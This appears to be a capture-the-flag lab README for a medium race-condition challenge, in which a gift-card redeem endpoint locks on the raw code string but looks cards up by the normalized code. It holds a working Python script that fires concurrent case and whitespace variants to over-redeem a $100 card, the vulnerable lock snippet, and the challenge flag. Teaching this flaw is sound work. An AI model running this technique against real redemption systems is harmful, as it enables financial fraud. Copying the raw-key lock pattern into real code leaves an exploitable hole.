# Race Condition (TOCTOU) — Medium

**Category:** 08-business-logic
**Flag:** `FLAG{race_condition_medium_ok}` (returned once more than $100 has been redeemed from a $100 card)

## Objective

Firing the exact same code concurrently is blocked now. Try firing
case/whitespace variants of it instead.

## Run

```bash
./run.sh   # port 16202
```

## Python

```python
import json, urllib.request, concurrent.futures

variants = ["GIFT100", "gift100", " GIFT100", "GIFT100 ", "GiFt100"]

def fire(code):
    body = json.dumps({"code": code, "amount": 100}).encode()
    req = urllib.request.Request("http://localhost:16202/api/redeem", data=body,
                                  headers={"Content-Type": "application/json"}, method="POST")
    return urllib.request.urlopen(req).read().decode()

with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
    for r in ex.map(fire, variants):
        print(r)
```

## The Bug

```js
if (locks.has(rawCode)) return res.status(409)...;   // 🚨 locks the RAW string
const card = cards[normalize(rawCode)];                 // but looks up the NORMALIZED one
```

Five requests, five differently-formatted versions of the same card
code — five different lock keys, zero actual blocking. The lock only
protects against literal duplicate requests, not the underlying
resource it's meant to guard.
